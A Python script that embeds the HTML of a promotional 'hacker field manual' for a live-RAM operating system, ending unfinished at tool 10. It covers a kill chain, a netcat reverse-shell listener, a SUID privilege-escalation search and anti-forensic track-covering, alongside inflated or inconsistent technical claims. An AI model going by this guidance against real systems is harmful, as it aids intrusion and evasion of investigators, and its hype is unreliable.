# -*- coding: utf-8 -*-
"""
Yellow-Flash OS // Master Cyber Warrior Field Manual (Complete Unabridged Edition v4.5)
Author: Ayush Ghrit Kaushik (Minato Namikaze)
Architecture: Dual-Core Amnesic Offense/Defense | AAYU Intent-to-Silicon
"""

import os
import sys
import subprocess
import shutil

sys.stdout.reconfigure(encoding='utf-8')

OUTPUT_DIR = "d:/yellow-flash/output"
HTML_PATH = os.path.join(OUTPUT_DIR, "Yellow-Flash-OS-Ultimate-Hacker-Guide.html")
PDF_PATH = "d:/yellow-flash/Yellow-Flash-OS-Ultimate-Hacker-Guide.pdf"
PDF_OUT_PATH = os.path.join(OUTPUT_DIR, "Yellow-Flash-OS-Ultimate-Hacker-Guide.pdf")

html_content = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Yellow-Flash OS // The Sovereign Cyber Warrior Field Manual</title>
<style>
  @page {
    size: A4;
    margin: 14mm 14mm 14mm 14mm;
    @bottom-right {
      content: "Page " counter(page);
      font-size: 8pt;
      color: #ffd700;
      font-family: 'Consolas', monospace;
    }
  }
  body {
    background-color: #0b0f19;
    color: #e2e8f0;
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
    font-size: 9.5pt;
    line-height: 1.55;
    margin: 0;
    padding: 0;
  }
  .page-break {
    page-break-before: always;
  }
  .cover {
    height: 100vh;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    text-align: center;
    background: radial-gradient(circle at center, #1e293b 0%, #0b0f19 80%);
    border: 3px solid #ffd700;
    box-sizing: border-box;
    padding: 40px;
    margin-bottom: 20px;
  }
  .cover h1 {
    font-size: 34pt;
    font-weight: 900;
    color: #ffd700;
    letter-spacing: 4px;
    margin: 0 0 10px 0;
    text-shadow: 0 0 20px rgba(255, 215, 0, 0.4);
    font-family: 'Consolas', monospace;
  }
  .cover h2 {
    font-size: 15pt;
    color: #38bdf8;
    letter-spacing: 2px;
    margin: 0 0 25px 0;
    font-weight: 600;
  }
  .cover .badge {
    display: inline-block;
    padding: 8px 18px;
    background: rgba(255, 215, 0, 0.15);
    border: 1px solid #ffd700;
    color: #ffd700;
    border-radius: 20px;
    font-size: 9.5pt;
    font-weight: bold;
    letter-spacing: 1px;
    margin-bottom: 30px;
  }
  .cover .meta {
    font-family: 'Consolas', monospace;
    font-size: 10pt;
    color: #94a3b8;
    line-height: 1.8;
  }
  .cover .meta span {
    color: #f8fafc;
    font-weight: bold;
  }
  h1, h2, h3, h4 {
    color: #ffd700;
    font-family: 'Consolas', monospace;
    margin-top: 22px;
    margin-bottom: 10px;
  }
  h1 {
    font-size: 19pt;
    border-bottom: 2px solid #ffd700;
    padding-bottom: 6px;
    letter-spacing: 1px;
  }
  h2 {
    font-size: 14pt;
    color: #38bdf8;
    border-bottom: 1px dashed rgba(56, 189, 248, 0.4);
    padding-bottom: 4px;
  }
  h3 {
    font-size: 11pt;
    color: #a855f7;
  }
  p, ul, ol {
    margin: 6px 0 10px 0;
  }
  li {
    margin-bottom: 4px;
  }
  code {
    background: #1e293b;
    color: #38bdf8;
    padding: 2px 5px;
    border-radius: 4px;
    font-family: 'Consolas', monospace;
    font-size: 9pt;
  }
  pre {
    background: #030712;
    border: 1px solid #1e293b;
    border-left: 4px solid #ffd700;
    color: #34d399;
    padding: 10px 14px;
    border-radius: 6px;
    font-family: 'Consolas', monospace;
    font-size: 8.5pt;
    line-height: 1.45;
    overflow-x: auto;
    margin: 10px 0;
    white-space: pre-wrap;
    word-break: break-all;
  }
  .box-warning {
    background: rgba(239, 68, 68, 0.1);
    border-left: 4px solid #ef4444;
    padding: 10px 14px;
    border-radius: 6px;
    margin: 12px 0;
  }
  .box-info {
    background: rgba(56, 189, 248, 0.1);
    border-left: 4px solid #38bdf8;
    padding: 10px 14px;
    border-radius: 6px;
    margin: 12px 0;
  }
  .box-success {
    background: rgba(16, 185, 129, 0.1);
    border-left: 4px solid #10b981;
    padding: 10px 14px;
    border-radius: 6px;
    margin: 12px 0;
  }
  table {
    width: 100%;
    border-collapse: collapse;
    margin: 12px 0;
    font-size: 8.5pt;
  }
  th, td {
    border: 1px solid #1e293b;
    padding: 7px 10px;
    text-align: left;
  }
  th {
    background: #1e293b;
    color: #ffd700;
    font-family: 'Consolas', monospace;
  }
  tr:nth-child(even) {
    background: rgba(15, 23, 42, 0.6);
  }
  .toc-item {
    display: flex;
    justify-content: space-between;
    padding: 5px 0;
    border-bottom: 1px dotted #334155;
    font-family: 'Consolas', monospace;
    font-size: 9.5pt;
  }
  .toc-item a {
    color: #e2e8f0;
    text-decoration: none;
  }
  .toc-item span {
    color: #ffd700;
  }
</style>
</head>
<body>

<!-- COVER PAGE -->
<div class="cover">
  <div class="badge">TACTICAL MILITARY SPEC // STRICTLY AUTHORIZED & EDUCATIONAL</div>
  <h1>⚡ YELLOW-FLASH OS</h1>
  <h2>THE SOVEREIGN CYBER WARRIOR BIBLE</h2>
  <div style="font-size: 11pt; color: #94a3b8; max-width: 650px; margin-bottom: 25px; line-height: 1.6;">
    The Definitive Zero-to-Hero Mastery Manual: From Absolute Beginner to World-Class Sovereign Cyber Operator. Amnesic In-RAM Cyber Warfare, Physical Anti-Forensics, and High-Speed AAYU Execution.
  </div>
  <div class="meta">
    Creator & Architect: <span>Ayush Ghrit Kaushik (Minato Namikaze)</span><br>
    Architecture: <span>Dual-Core Amnesic Offensive/Defensive Cyber Engine</span><br>
    Form Factor: <span>24.3 MB Hybrid ISO | 100% Volatile RAM Execution</span><br>
    Tactical Arsenal: <span>55 Built-in Sovereign Cyber Weapons</span><br>
    Core Programming Language: <span>AAYU Intent-to-Silicon (v1.6.0 Native Speed)</span><br>
    Manual Version: <span>Master Edition v4.5 (Unabridged) | Year 2026</span>
  </div>
</div>

<div class="page-break"></div>

<!-- TABLE OF CONTENTS -->
<h1>📋 Complete Table of Contents</h1>
<p style="color: #94a3b8; font-size: 9pt;">This master manual is designed to take an operator with ZERO prior knowledge and systematically build them into an elite, sovereign cyber security warrior.</p>

<div class="toc-item"><a href="#part0">⚡ Part 0: The Physics of the Ghost (Forensic Invisibility & RAM Amnesia)</a><span>P. 3</span></div>
<div class="toc-item"><a href="#part1">🚀 Part 1: Zero-Knowledge Quickstart (From First Boot to Root Shell in 60s)</a><span>P. 5</span></div>
<div class="toc-item"><a href="#part2">💻 Part 2: Terminal Fear Eradication & Networking Fundamentals</a><span>P. 8</span></div>
<div class="toc-item"><a href="#part3">🎯 Part 3: The 5 Phases of World-Class Hacking (The Cyber Kill Chain)</a><span>P. 12</span></div>
<div class="toc-item"><a href="#part4">⚔️ Part 4: The 55-Weapon Sovereign Arsenal Deep Dive</a><span>P. 16</span></div>
<div class="toc-item"><a href="#part5">🗺️ Part 5: Real-World Tactical Mission Walkthroughs (Field Playbooks)</a><span>P. 24</span></div>
<div class="toc-item"><a href="#part6">🏆 Part 6: In-RAM CTF Academy Walkthroughs (`flash-lab`)</a><span>P. 29</span></div>
<div class="toc-item"><a href="#part7">🛡️ Part 7: Advanced Sentry, Evil Twin & System Doctor</a><span>P. 33</span></div>
<div class="toc-item"><a href="#part8">🤖 Part 8: In-RAM AI Advisory & Screen Cloaking Panic Decoys</a><span>P. 37</span></div>
<div class="toc-item"><a href="#part9">🌐 Part 9: Web Application Penetration Testing (OWASP Top 10 Decoded)</a><span>P. 40</span></div>
<div class="toc-item"><a href="#part10">💰 Part 10: The Bug Bounty Hunter's Roadmap ($1,000 - $10,000 Rewards)</a><span>P. 44</span></div>
<div class="toc-item"><a href="#part11">🔬 Part 11: Binary Reverse Engineering & CPU Stack Exploitation</a><span>P. 47</span></div>
<div class="toc-item"><a href="#part12">⚡ Part 12: AAYU Cyber-Scripting & High-Speed Automation</a><span>P. 51</span></div>
<div class="toc-item"><a href="#part13">🕵️ Part 13: Physical OpSec & The Sovereign "Burner Protocol"</a><span>P. 54</span></div>
<div class="toc-item"><a href="#appendix">📖 Appendix: The 55-Weapon Quick-Reference Tactical Matrix</a><span>P. 57</span></div>

<div class="page-break"></div>

<!-- PART 0 -->
<h1 id="part0">⚡ Part 0: The Physics of the Ghost (Forensic Invisibility & RAM Amnesia)</h1>

<h2>1. Why Traditional Operating Systems Betray You</h2>
<p>Most beginners believe that pressing "Delete", using "Incognito Mode", or running a VPN makes them untraceable. <strong>This is an absolute illusion.</strong> Modern commercial operating systems (Windows, macOS, Ubuntu, and even default Kali Linux) are engineered for telemetry, persistence, and forensic auditing.</p>

<p>Every single action you perform on a standard OS leaves forensic artifacts permanently burned into the physical storage controller:</p>
<ul>
  <li><strong>Windows Event Logs & Registry Hives:</strong> Logs every process execution (Event ID 4688), USB insertion, Wi-Fi BSSID connection, and user login with nanosecond timestamps.</li>
  <li><strong>NTFS $MFT & $LogFile:</strong> Even when a file is deleted, its metadata, filename, exact sector offsets, and creation dates remain in the Master File Table journal.</li>
  <li><strong>Ext4/Btrfs Journaling:</strong> Linux file systems maintain write journals that survive reboots, allowing forensic analysts using EnCase, Autopsy, or FTK Imager to reconstruct deleted scripts.</li>
  <li><strong>Swap Partitions:</strong> When physical RAM fills up, the OS flushes plaintext passwords, cryptographic private keys, and terminal commands to the disk's swap partition.</li>
  <li><strong>Browser & DNS Caches:</strong> Local resolver caches log every domain queried, while browser databases (SQLite) store cookies, canvas fingerprints, and WebRTC leak vectors.</li>
</ul>

<h2>2. The Yellow-Flash Solution: 100% Volatile Amnesic RAM</h2>
<p>Yellow-Flash OS operates under a completely different paradigm derived from sovereign military defense and volatile silicon physics:</p>

<pre>
+--------------------------------------------------------------------------------+
|                        YELLOW-FLASH PHYSICAL SILICON STATE                     |
|                                                                                |
|  [ HOST STORAGE (NVMe / SSD / HDD) ] ---> [ HARDWARE WRITE-LOCK: read_only=1 ] |
|                                                    |                           |
|                                                    X  (ZERO BYTES WRITTEN)     |
|                                                                                |
|  [ CPU CORE ] <====> [ VOLATILE SYSTEM RAM (RAMDISK) ] <====> [ AIR-GAP NET ]   |
|                                    |                                           |
|                         [ POWER INTERRUPTED / REBOOT ]                         |
|                                    |                                           |
|                                    v                                           |
|                     [ CAPACITOR DISCHARGE: 0.00V ]                             |
|                     [ 100% BIT LEVEL OBLIVION ]                                |
+--------------------------------------------------------------------------------+
</pre>

<div class="box-info">
  <strong>The Principle of Dynamic RAM Volatility:</strong> Dynamic Random-Access Memory (DRAM) stores each bit of data in a microscopic capacitor paired with a transistor. To hold data, these capacitors must be actively refreshed thousands of times per second. The millisecond power is disconnected, capacitor voltage drops to zero. Within seconds at room temperature, all charges dissipate into thermal noise. <strong>Nothing remains. No filesystem journal, no event log, no registry entry.</strong>
</div>

<h2>3. Hardware Write-Locking & Cold-Boot Protection</h2>
<p>Yellow-Flash OS mounts all local block devices (`/dev/sd*`, `/dev/nvme*`) in strict read-only mode with the kernel parameter `read_only=1`. The host hard drive cannot be written to even by `root` unless explicitly remounted by the operator.</p>

<p>To defeat <em>Cold-Boot Attacks</em> (where an adversary sprays liquid nitrogen onto RAM chips to freeze capacitor decay and read residual data), Yellow-Flash OS provides <code>flash-nuke</code>, <code>flash-wipe</code>, and <code>flash-watchdog</code>. These tools overwrite unallocated RAM pools with cryptographically random entropy from <code>/dev/urandom</code> and 0xFF bit-flips before issuing an instantaneous hardware poweroff via the Linux kernel System Request trigger (`echo o > /proc/sysrq-trigger`).</p>

<div class="page-break"></div>

<!-- PART 1 -->
<h1 id="part1">🚀 Part 1: Zero-Knowledge Quickstart (First Boot to Root in 60s)</h1>

<h2>1. System Requirements & Architecture</h2>
<p>Yellow-Flash OS was engineered to boot on virtually any x86_64 computer manufactured in the last 15 years:</p>
<ul>
  <li><strong>Processor:</strong> 64-bit x86_64 CPU (Intel Core 2 Duo or AMD Athlon 64 or newer).</li>
  <li><strong>Memory (RAM):</strong> Minimum 256 MB RAM (512 MB or 1 GB recommended for high-speed packet captures).</li>
  <li><strong>Storage:</strong> ZERO disk space required. The OS runs entirely within a 24.3 MB RAM disk.</li>
  <li><strong>Boot Firmware:</strong> Native Hybrid Limine Bootloader supporting UEFI (64-bit & 32-bit) and legacy BIOS MBR.</li>
</ul>

<h2>2. Method A: 1-Click Launch on Windows (Practice & Lab)</h2>
<p>If you are on a Windows machine and want to practice immediately without touching your BIOS:</p>
<ol>
  <li>Navigate to your Yellow-Flash folder: <code>d:\yellow-flash</code>.</li>
  <li>Double-click <code>run.bat</code> (or double-click the desktop shortcut <code>Yellow-Flash OS</code>).</li>
  <li>QEMU will launch instantly with WHPX hardware virtualization:
    <pre>
# run.bat execution command:
qemu-system-x86_64.exe -m 512M -smp 2 -accel whpx -accel tcg ^
  -cdrom d:\yellow-flash\output\yellow-flash-os.iso ^
  -boot d -net nic,model=virtio -net user -serial stdio
    </pre>
  </li>
  <li>The Cyberpunk Limine bootloader will appear for 1 second, followed by the lightning-fast Linux kernel unpack. In <strong>2.5 seconds</strong>, you will be greeted by the Yellow-Flash ASCII banner and a root shell!</li>
</ol>

<h2>3. Method B: Bootable USB Drive (Bare-Metal Laptop/PC)</h2>
<p>For field operations, red-teaming, or true sovereign amnesic computing on physical hardware:</p>
<ol>
  <li>Insert any USB flash drive (even an old 128 MB or 512 MB USB drive will work!).</li>
  <li>Open <strong>Rufus</strong> (or Ventoy):
    <ul>
      <li><strong>Device:</strong> Select your USB drive.</li>
      <li><strong>Boot selection:</strong> Choose <code>yellow-flash-os.iso</code> (24.3 MB).</li>
      <li><strong>Partition scheme:</strong> MBR (for universal BIOS and UEFI support).</li>
      <li><strong>Target system:</strong> BIOS or UEFI.</li>
      <li>Click <strong>START</strong> (Select "Write in DD Image mode" if prompted).</li>
    </ul>
  </li>
  <li>Plug the USB drive into the target computer, restart, and press your boot menu key (<code>F12</code>, <code>F11</code>, <code>F9</code>, or <code>Esc</code>).</li>
  <li>Select your USB drive. Within 3 seconds, you are operating as <code>root</code> in 100% volatile RAM.</li>
</ol>

<h2>4. The First 60 Seconds: Terminal vs Cyberpunk TUI</h2>
<p>Once booted, you are automatically logged in as the superuser (<code>root</code>). You have two primary interfaces:</p>

<table style="width:100%">
  <tr>
    <th style="width:30%">Command</th>
    <th style="width:70%">Purpose & Experience</th>
  </tr>
  <tr>
    <td><code>flash-menu</code></td>
    <td><strong>Cyberpunk Interactive TUI:</strong> A clean, visual menu designed for beginners. Lets you run network scans, Wi-Fi audits, CTF labs, and OpSec shields with simple arrow keys or number presses.</td>
  </tr>
  <tr>
    <td><code>flash</code></td>
    <td><strong>Unified Command-Line Interface:</strong> The professional command router. Displays live system telemetry (uptime, RAM consumption, hostname) and categorized tool shortcuts.</td>
  </tr>
  <tr>
    <td><code>flash-doctor</code></td>
    <td><strong>1-Second OpSec Diagnostic Radar:</strong> Audits your memory amnesia, kernel hardening (`kptr_restrict`), ASLR level, and firewall status before beginning an operation.</td>
  </tr>
</table>

<div class="page-break"></div>

<!-- PART 2 -->
<h1 id="part2">💻 Part 2: Terminal Fear Eradication & Networking Fundamentals</h1>

<h2>1. Eradicating Terminal Fear: The 15 Core Commands</h2>
<p>The single biggest barrier for beginners is the blinking cursor of a black terminal. Understand this: <strong>a terminal is simply a direct conversation with the computer's CPU without a slow graphical middleman.</strong></p>

<p>Every command follows a simple grammar: <code>COMMAND [OPTIONS] [TARGET]</code>.</p>

<table>
  <tr>
    <th>Command</th>
    <th>What It Does</th>
    <th>Real Hacker Example</th>
  </tr>
  <tr>
    <td><code>pwd</code></td>
    <td>Print Working Directory (Where am I?)</td>
    <td><code>pwd</code> &rarr; <code>/root</code></td>
  </tr>
  <tr>
    <td><code>ls -la</code></td>
    <td>List all files, including hidden dotfiles and permissions</td>
    <td><code>ls -la /tmp</code> (Inspect RAM disk contents)</td>
  </tr>
  <tr>
    <td><code>cd &lt;path&gt;</code></td>
    <td>Change Directory (Move to another folder)</td>
    <td><code>cd /bin</code> (Move to weapon directory)</td>
  </tr>
  <tr>
    <td><code>cat &lt;file&gt;</code></td>
    <td>Display the entire text contents of a file</td>
    <td><code>cat /etc/resolv.conf</code> (View active DNS servers)</td>
  </tr>
  <tr>
    <td><code>grep &lt;pattern&gt;</code></td>
    <td>Search for specific words or patterns inside text</td>
    <td><code>cat log.txt | grep "PASSWORD"</code></td>
  </tr>
  <tr>
    <td><code>awk '{print $1}'</code></td>
    <td>High-speed text column processor</td>
    <td><code>cat /proc/uptime | awk '{print $1}'</code></td>
  </tr>
  <tr>
    <td><code>find &lt;path&gt;</code></td>
    <td>Search the entire filesystem for files by name/type</td>
    <td><code>find / -name "*.pcap" 2&gt;/dev/null</code></td>
  </tr>
  <tr>
    <td><code>ps aux</code></td>
    <td>List every running process in memory</td>
    <td><code>ps aux | grep flash</code></td>
  </tr>
  <tr>
    <td><code>kill -9 &lt;PID&gt;</code></td>
    <td>Force-terminate a process by Process ID</td>
    <td><code>kill -9 1337</code></td>
  </tr>
  <tr>
    <td><code>chmod +x &lt;file&gt;</code></td>
    <td>Make a script executable</td>
    <td><code>chmod +x exploit.ay</code></td>
  </tr>
  <tr>
    <td><code>curl -s &lt;url&gt;</code></td>
    <td>Download or interact with web servers via HTTP/HTTPS</td>
    <td><code>curl -s https://api.ipify.org</code></td>
  </tr>
  <tr>
    <td><code>df -h</code></td>
    <td>Check free disk/RAM space in human-readable units</td>
    <td><code>df -h /tmp</code></td>
  </tr>
  <tr>
    <td><code>free -m</code></td>
    <td>Inspect volatile RAM usage in Megabytes</td>
    <td><code>free -m</code></td>
  </tr>
  <tr>
    <td><code>ifconfig / ip a</code></td>
    <td>Inspect network interfaces, IP addresses, MAC addresses</td>
    <td><code>ip link show eth0</code></td>
  </tr>
  <tr>
    <td><code>dmesg</code></td>
    <td>Inspect Linux kernel ring buffer for hardware events</td>
    <td><code>dmesg | grep -i usb</code></td>
  </tr>
</table>

<h2>2. How Computer Networking Actually Works</h2>
<p>To hack or defend networks, you must understand how data travels from one machine to another across the wire or through the air.</p>

<h3>A. IP Addresses: Public vs Private</h3>
<ul>
  <li><strong>Private IPs (Local Area Network - LAN):</strong> Used inside your home, office, or lab. Routers never route these onto the global internet:
    <ul>
      <li><code>192.168.0.0</code> &ndash; <code>192.168.255.255</code> (Most home Wi-Fi routers)</li>
      <li><code>10.0.0.0</code> &ndash; <code>10.255.255.255</code> (Large enterprise networks)</li>
      <li><code>172.16.0.0</code> &ndash; <code>172.31.255.255</code> (Data centers and clouds)</li>
    </ul>
  </li>
  <li><strong>Public IPs (Wide Area Network - WAN):</strong> Your router's external face to the world, assigned by your ISP. Every website you visit sees this public IP.</li>
</ul>

<h3>B. Subnet Masks & CIDR Notation Demystified</h3>
<p>When you see <code>192.168.1.0/24</code>, the <code>/24</code> (Subnet Mask <code>255.255.255.0</code>) means the first 24 bits (the first 3 numbers: <code>192.168.1</code>) identify the <em>network</em>, and the remaining 8 bits identify the <em>individual devices</em> (hosts from <code>.1</code> to <code>.254</code>). The address <code>.255</code> is reserved for broadcasting to all devices simultaneously.</p>

<h3>C. MAC Addresses: Hardware Fingerprints</h3>
<p>A MAC (Media Access Control) address is a 48-bit physical identifier burned into your network card (e.g., <code>00:1A:2B:3C:4D:5E</code>). <strong>Whenever you connect to public Wi-Fi, the router logs your MAC address forever.</strong> This is why Yellow-Flash includes <code>flash-spoof</code>: it dynamically scrambles your MAC address into a random vendor-valid identity before the network interface transmits a single packet.</p>

<h3>D. The TCP 3-Way Handshake (How Connections Are Born)</h3>
<p>Transmission Control Protocol (TCP) ensures reliable, ordered data delivery. Before any data (like a web page or file) can be exchanged, a 3-step handshake occurs:</p>

<pre>
   CLIENT (Attacker/Browser)                      SERVER (Target Web Server)
            |                                                 |
            | ---------- STEP 1: [SYN] (Synchronize) -------> |  "Hey, can we talk?"
            |                                                 |
            | <--------- STEP 2: [SYN + ACK] (Acknowledge) -- |  "Yes! I'm here. Let's sync."
            |                                                 |
            | ---------- STEP 3: [ACK] (Acknowledged) ------> |  "Great! Connection established."
            |                                                 |
            | <============ ENCRYPTED DATA FLOW =============>|
</pre>

<div class="box-warning">
  <strong>The SYN Flood & Port Scan Secret:</strong> In a standard TCP connect scan, the client completes all 3 steps. In a stealth SYN scan (used by <code>flash-scan</code>), the client sends Step 1 ([SYN]). If the server replies with [SYN+ACK], the port is <strong>OPEN</strong>. The client immediately sends a [RST] (Reset) packet instead of [ACK], aborting the connection before the server can log an established session!
</div>

<h3>E. Crucial Ports Every Hacker Must Memorize</h3>
<table>
  <tr>
    <th>Port</th>
    <th>Protocol / Service</th>
    <th>Tactical Pentesting Significance</th>
  </tr>
  <tr>
    <td><strong>21</strong></td>
    <td>FTP (File Transfer Protocol)</td>
    <td>Often misconfigured with anonymous logins (<code>anonymous:anonymous</code>) or cleartext credentials.</td>
  </tr>
  <tr>
    <td><strong>22</strong></td>
    <td>SSH (Secure Shell)</td>
    <td>Encrypted remote shell. Targets for weak password brute-forcing (<code>flash-crack</code>) or leaked private keys.</td>
  </tr>
  <tr>
    <td><strong>25</strong></td>
    <td>SMTP (Simple Mail Transfer)</td>
    <td>Mail server. Can be probed for user enumeration (<code>VRFY</code>, <code>EXPN</code> commands) and open mail relays.</td>
  </tr>
  <tr>
    <td><strong>53</strong></td>
    <td>DNS (Domain Name System)</td>
    <td>Resolves domains to IPs. Vulnerable to DNS cache poisoning, zone transfers (<code>AXFR</code>), and plaintext interception.</td>
  </tr>
  <tr>
    <td><strong>80 / 443</strong></td>
    <td>HTTP / HTTPS</td>
    <td>Web applications. Prime vectors for SQL Injection, XSS, SSRF, authentication bypass, and command injection.</td>
  </tr>
  <tr>
    <td><strong>445</strong></td>
    <td>SMB (Server Message Block)</td>
    <td>Windows file sharing. The vector of historic exploits like EternalBlue (MS17-010) and WannaCry ransomware.</td>
  </tr>
  <tr>
    <td><strong>3389</strong></td>
    <td>RDP (Remote Desktop Protocol)</td>
    <td>Windows graphical desktop access. Vulnerable to BlueKeep (CVE-2019-0708) and brute-force credential stuffing.</td>
  </tr>
</table>

<div class="page-break"></div>

<!-- PART 3 -->
<h1 id="part3">🎯 Part 3: The 5 Phases of World-Class Hacking (The Cyber Kill Chain)</h1>

<p>Amateurs jump directly to running exploit tools without understanding their target. <strong>Elite operators follow a rigorous, disciplined 5-phase methodology.</strong> When you follow these five phases, your success rate rises from 5% to over 95%.</p>

<pre>
   +-------------------------------------------------------------------------------+
   |                      THE 5 PHASES OF THE CYBER KILL CHAIN                     |
   |                                                                               |
   |  [ PHASE 1: RECON ]   ---> [ PHASE 2: SCANNING ] ---> [ PHASE 3: ACCESS ]     |
   |   Passive OSINT              Port Enumeration           Vulnerability Exploit |
   |   DNS Interrogation          Banner Grabbing            Reverse Shell Stager  |
   |                                                                 |             |
   |  [ PHASE 5: COVER TRACKS ] <--- [ PHASE 4: POST-EXPLOITATION ] <+             |
   |   Anti-Forensic Wipe              Privilege Escalation (Root)                 |
   |   Amnesic Poweroff                Internal Pivoting & Lateral Move            |
   +-------------------------------------------------------------------------------+
</pre>

<h2>Phase 1: Reconnaissance (Information Gathering)</h2>
<p>Recon is 80% of hacking. The more you know about your target's infrastructure, domains, subdomains, cloud buckets, and email formats, the more attack vectors you unlock.</p>
<ul>
  <li><strong>Passive Recon:</strong> Interrogating public records without sending a single packet to the target's servers (Google Dorking, Shodan, Censys, Whois, DNS historical records). The target has zero idea you are investigating them.</li>
  <li><strong>Active Recon:</strong> Interacting directly with the target's name servers and hosts (DNS zone transfers, banner grabbing, ping sweeps). Run <code>flash-dns target.com</code> and <code>flash-recon target.com</code>.</li>
</ul>

<h2>Phase 2: Scanning & Enumeration</h2>
<p>Once you have identified target IP addresses, you systematically discover which doors (ports) are open and which software versions are running behind those doors.</p>
<ul>
  <li>Execute a high-speed subnet sweep: <code>flash-scan 192.168.1.50 1 1000</code>.</li>
  <li>Probe running service banners: An open port 80 running <code>Apache 2.4.49</code> is instantly vulnerable to Path Traversal and Remote Code Execution (CVE-2021-41773).</li>
  <li>Audit for known CVEs: Run <code>flash-vuln target-ip</code> to query vulnerability databases automatically.</li>
</ul>

<h2>Phase 3: Gaining Access (Exploitation)</h2>
<p>With an identified vulnerability and precise version number, you deliver an exploit payload to execute code on the remote machine.</p>
<ul>
  <li>Generate a stealthy, non-detected reverse shell using <code>flash-payload</code>.</li>
  <li>Set up an in-memory listener: <code>nc -lvp 4444</code> or <code>flash-sniff</code>.</li>
  <li>Trigger the vulnerability (e.g., via SQL injection, buffer overflow, or unauthenticated API call). The target machine connects back to your listener, giving you a remote command shell!</li>
</ul>

<h2>Phase 4: Post-Exploitation & Privilege Escalation</h2>
<p>When you first get a shell, you are typically a low-privileged user (e.g., <code>www-data</code> on Linux or <code>DefaultAppPool</code> on Windows). You cannot dump hashes or access sensitive system files until you elevate privileges to <code>root</code> or <code>SYSTEM</code>.</p>
<ul>
  <li>Inspect for misconfigured SUID binaries: <code>find / -perm -u=s -type f 2>/dev/null</code>.</li>
  <li>Search for plaintext credentials stored in configuration files or memory caches.</li>
  <li>Perform internal pivoting: Use the compromised machine as a proxy (<code>flash-tunnel</code>) to scan and attack internal servers that are unreachable from the public internet.</li>
</ul>

<h2>Phase 5: Covering Tracks & Anti-Forensic Amnesia</h2>
<p>On traditional operating systems, an attacker must spend hours editing event logs, scrubbing bash history, and wiping temp directories (often leaving detectable gaps). <strong>In Yellow-Flash OS, covering tracks is physically automated:</strong></p>
<ul>
  <li>All exploit payloads, wordlists, and logs resided exclusively in volatile RAM (<code>/tmp</code>).</li>
  <li>Execute <code>flash-nuke</code> or <code>flash-wipe</code>: DRAM pools are scrambled with random bytes and bit-flips, filesystem caches dropped, and power cut. <strong>Zero forensic footprints remain on the operator's machine.</strong></li>
</ul>

<div class="page-break"></div>

<!-- PART 4 -->
<h1 id="part4">⚔️ Part 4: The 55-Weapon Sovereign Arsenal Deep Dive</h1>

<p>Yellow-Flash OS comes equipped with 55 precision cyber weapons built directly into <code>/bin</code>. Each tool is written in pure, high-speed POSIX shell, optimized C, or native AAYU bytecode. No Python overhead, no bloat, zero dependencies.</p>

<h2>Category 1: Defense, Stealth & Physical Anti-Forensics</h2>

<div class="box-info">
  <strong>1. <code>flash-nuke</code> &mdash; Extreme Anti-Cold-Boot Memory Scrambler</strong><br>
  Terminates all userland processes, overwrites volatile DRAM pools with 16MB of cryptographically random entropy from <code>/dev/urandom</code> followed by binary 0xFF bit-flips, purges kernel page caches, and triggers an instantaneous hardware power collapse via SysRq trigger. Defeats liquid nitrogen forensic RAM imaging.
  <pre>Usage: flash-nuke</pre>
</div>

<div class="box-info">
  <strong>2. <code>flash-watchdog</code> &mdash; Physical USB Hotplug & Anti-Tamper Daemon</strong><br>
  Runs as an ultra-fast background daemon monitoring the physical USB bus. If the boot USB drive is physically yanked or snatched by an adversary, the watchdog detects the disconnect in under 30 milliseconds, immediately renders a decoy screen (`flash-panic`), and triggers `flash-nuke`.
  <pre>Usage: flash-watchdog [arm | disarm | trigger | status]</pre>
</div>

<div class="box-info">
  <strong>3. <code>flash-doctor</code> &mdash; 1-Second OpSec Diagnostic Radar</strong><br>
  Audits 8 critical security parameters of your running machine in under 1.2 seconds: Storage write-locks (`read_only=1`), Swap amnesia (disabled), Kernel pointer protection (`kptr_restrict=2`), Anti-Pegasus ASLR (Level 2), eBPF execution locks, ICMP stealth mode, and active RAM volatility status.
  <pre>Usage: flash-doctor</pre>
</div>

<div class="box-info">
  <strong>4. <code>flash-shield</code> &mdash; Kernel Sysctl & Iptables Hardening</strong><br>
  Instantly applies aggressive Linux kernel sysctl variables: disables IP forwarding, ignores ICMP ping requests (making your machine an invisible black hole to port scans), drops source-routed packets, and enables SYN cookies to defeat Denial of Service attacks.
  <pre>Usage: flash-shield [status]</pre>
</div>

<div class="box-info">
  <strong>5. <code>flash-spoof</code> &mdash; Dynamic MAC & Hostname Cloaking</strong><br>
  Shuts down the network interface, generates a vendor-valid randomized MAC address (spoofing legitimate hardware manufacturers like Apple, Intel, or Samsung), scrambles your system hostname to a random generic string (e.g., <code>WORKSTATION-9B4F</code>), and brings the interface back up.
  <pre>Usage: flash-spoof [interface]</pre>
</div>

<div class="box-info">
  <strong>6. <code>flash-ghost</code> &mdash; 1-Click Total Network Invisibility</strong><br>
  Combines MAC spoofing, kernel stealth mode, firewall drop rules, and IPv6 unbinding into a single instant command. Your device stops responding to ARP requests, broadcast pings, and NetBIOS interrogations.
  <pre>Usage: flash-ghost [on | off]</pre>
</div>

<div class="box-info">
  <strong>7. <code>flash-doh</code> &mdash; Zero-Leak DNS-over-HTTPS Privacy Engine</strong><br>
  Bypasses local ISP DNS surveillance and censorship by encrypting all DNS lookups over HTTPS (Port 443) using high-speed privacy resolvers (Quad9 or Cloudflare). Eliminates cleartext DNS leakage.
  <pre>Usage: flash-doh [on | off | test]</pre>
</div>

<div class="box-info">
  <strong>8. <code>flash-arp</code> &mdash; Anti-MITM Gateway Binding Sentry</strong><br>
  Discovers your default router gateway's legitimate MAC address and binds it into a permanent static kernel ARP entry. Any attacker attempting an ARP poisoning attack on your local network is immediately detected and blocked.
  <pre>Usage: flash-arp [monitor | bind]</pre>
</div>

<div class="box-info">
  <strong>9. <code>flash-panic</code> &mdash; Instant Screen Cloaking & Decoy Engine</strong><br>
  If an unauthorized person walks into your room or approaches your workstation, one keystroke instantly replaces your hacker terminal with an authentic, pixel-perfect <strong>Windows 11 Blue Screen of Death (BSOD)</strong> or a vintage <strong>Phoenix BIOS Hard Disk Failure screen</strong>. Pressing <code>[Ctrl+C]</code> returns you safely to your work.
  <pre>Usage: flash-panic [bsod | bios]</pre>
</div>

<div class="box-info">
  <strong>10. <code>flash-deadman</code> &mdash; Physical Hardware Anti-Tamper Switch</strong><br>
  Hardware monitoring sentry that links USB/tamper trigger to memory wipe.
